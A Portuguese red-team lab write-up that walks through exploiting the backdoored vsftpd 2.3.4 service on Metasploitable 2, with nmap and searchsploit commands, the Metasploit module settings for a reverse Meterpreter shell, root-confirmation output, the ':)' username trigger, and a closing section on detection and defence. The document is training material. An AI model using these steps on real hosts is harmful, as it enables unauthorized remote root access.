# Lab Red Team — Do Nmap ao Metasploit: vsftpd 2.3.4 no Metasploitable 2

**Data:** 12/12/2026
**Ambiente:** laboratório isolado (VirtualBox, rede interna)
**Atacante:** Kali Linux — 10.10.10.101
**Alvo:** Metasploitable 2 — 10.10.10.100 (Ubuntu 8.04, kernel 2.6.24)
**Objetivo:** percorrer o fluxo completo de um teste de invasão autorizado: reconhecimento → enumeração → pesquisa de vulnerabilidade → exploração → confirmação de privilégio.

> Todos os comandos foram executados apenas no laboratório isolado. Em ambiente real, exploração só com autorização por escrito e escopo fechado.

## 1. Reconhecimento e enumeração com Nmap

Scan com scripts padrão do NSE, que conversam com cada serviço e trazem informação extra (título de página, certificado, modo de segurança, nome da máquina):

```bash
nmap -sC 10.10.10.100
```

Versão completa, com detecção de serviço/versão e saída salva em arquivo:

```bash
nmap -sV -sC -oN scan-metasploitable.txt 10.10.10.100
```

### O que o scan encontrou (resumo)

| Porta | Serviço | Observação |
|---|---|---|
| 21 | FTP vsftpd 2.3.4 | Login anônimo aceito, texto puro |
| 22 | SSH | Chave DSA 1024 bits (fraca) |
| 23 | Telnet | Login remoto sem criptografia |
| 25 | SMTP | VRFY aceito, SSLv2 com cifras fracas |
| 53 | DNS BIND 9.4.2 | Versão antiga |
| 80 | HTTP | Título "Metasploitable2 - Linux" |
| 111 | rpcbind | NFS e mountd expostos |
| 139/445 | SMB Samba 3.0.20 | `message_signing: disabled (dangerous, but default)` |
| 512/513/514 | exec/login/shell | Serviços "r" antigos, baseados em confiança |
| 1099 | rmiregistry | Java RMI |
| 1524 | ingreslock | Shell root sem senha (clássico do lab) |
| 2049 | NFS | Compartilhamento de arquivos |
| 2121 | ccproxy-ftp | FTP alternativo |
| 3306 | MySQL 5.0.51a | Banco exposto, versão de 2008 |
| 5432 | PostgreSQL | Certificado vencido em 2010 |
| 5900 | VNC | Acesso gráfico remoto |
| 6000 | X11 | Interface gráfica exposta |
| 6667 | IRC | Chat |
| 8009 | ajp13 | Tomcat AJP |
| 8180 | HTTP Apache Tomcat/5.5 | Versão antiga |

Achado decisivo: no bloco `ftp-syst`, o servidor se apresentou como **vsFTPD 2.3.4** — a versão cujo pacote foi adulterado em 2011 com um backdoor.

## 2. Pesquisa de vulnerabilidade com Searchsploit

Com serviço e versão identificados, a pesquisa de falha conhecida é feita offline no Kali:

```bash
searchsploit vsftpd 2.3.4
```

O resultado aponta o exploit do backdoor do vsftpd 2.3.4, que também existe como módulo do Metasploit. A escolha do caminho de entrada foi feita **pela versão**, não por tentativa e erro: versão com exploit conhecido vem primeiro na priorização.

## 3. Exploração com Metasploit

```bash
msfconsole
```

```text
use exploit/unix/ftp/vsftpd_234_backdoor
show options
set RHOSTS 10.10.10.100
check
```

O `check` confirmou o alvo antes da exploração:

```text
[+] 10.10.10.100:21 - FTP banner hints its vulnerable: 220 (vsFTPD 2.3.4)
[+] 10.10.10.100:21 - The target appears to be vulnerable. vsftpd 2.3.4 banner detected; backdoor may be present
```

### Erros encontrados no caminho (e o aprendizado)

1. **Alvo errado:** com `RHOSTS 10.10.10.101`, o `check` retornou `ConnectionRefused` — esse IP era o próprio Kali. O Metasploitable estava no **10.10.10.100**. Lição: IP de laboratório muda; o `check` antes do `exploit` evita atirar no alvo errado.
2. **LHOST não definido:** o `exploit` falhou com `OptionValidateError: LHOST`, porque o payload padrão é reverso — o alvo conecta de volta no atacante, que precisa declarar seu endereço.
3. **Payload inválido:** `set payload cmd/unix/interact` retornou "not valid" nesta versão do Metasploit. Solução: manter o payload padrão e definir o LHOST.

### Exploração bem-sucedida

```text
set LHOST 10.10.10.101
exploit
```

```text
[*] Started reverse TCP handler on 10.10.10.101:4444
[+] 10.10.10.100:21 - Backdoor has been spawned!
[*] Meterpreter session 1 opened (10.10.10.101:4444 -> 10.10.10.100:50406)
```

- **RHOSTS** = o alvo (10.10.10.100)
- **LHOST** = o atacante (10.10.10.101), para onde a conexão reversa volta, na porta 4444

## 4. Confirmação de privilégio

No Meterpreter, `whoami` não existe — são comandos próprios. A confirmação foi feita dos dois jeitos:

```text
meterpreter > getuid
Server username: root

meterpreter > sysinfo
Computer     : metasploitable.localdomain
OS           : Ubuntu 8.04 (Linux 2.6.24-16-server)
Architecture : i686

meterpreter > shell
whoami
root
id
uid=0(root) gid=0(root)
hostname
metasploitable
```

**Resultado: acesso root completo** ao alvo, a partir de um único serviço exposto.

## 5. Como o backdoor funciona

O módulo conecta na porta 21 e envia um nome de usuário terminando com `:)` e uma senha qualquer. O vsftpd adulterado reconhece o sinal e abre um shell na porta **6200**. O Metasploit então entrega a sessão (neste caso, Meterpreter via conexão reversa).

## 6. Leitura defensiva (Blue Team)

- **Como seria detectado:** conexão FTP incomum seguida de conexão de saída para porta estranha (4444) e abertura da porta 6200. Em log de FTP, firewall ou captura no Wireshark, isso salta aos olhos.
- **Como se defende:** manter serviços atualizados e com origem verificada; nunca expor FTP sem criptografia; fechar portas sem uso; monitorar conexões de saída.
- **Outros achados do scan que viram recomendação:** assinatura de mensagens SMB desligada (risco de relay), Telnet e serviços "r" abertos, bancos de dados expostos, certificados vencidos, cifras SSL quebradas.

## Conclusão

Fluxo completo executado e documentado: **scan → enumeração → pesquisa de vulnerabilidade → exploração → confirmação → leitura defensiva**. Um único serviço antigo e adulterado entregou o controle total da máquina — é por isso que inventário de portas e atualização de serviços são a base da defesa de qualquer empresa.
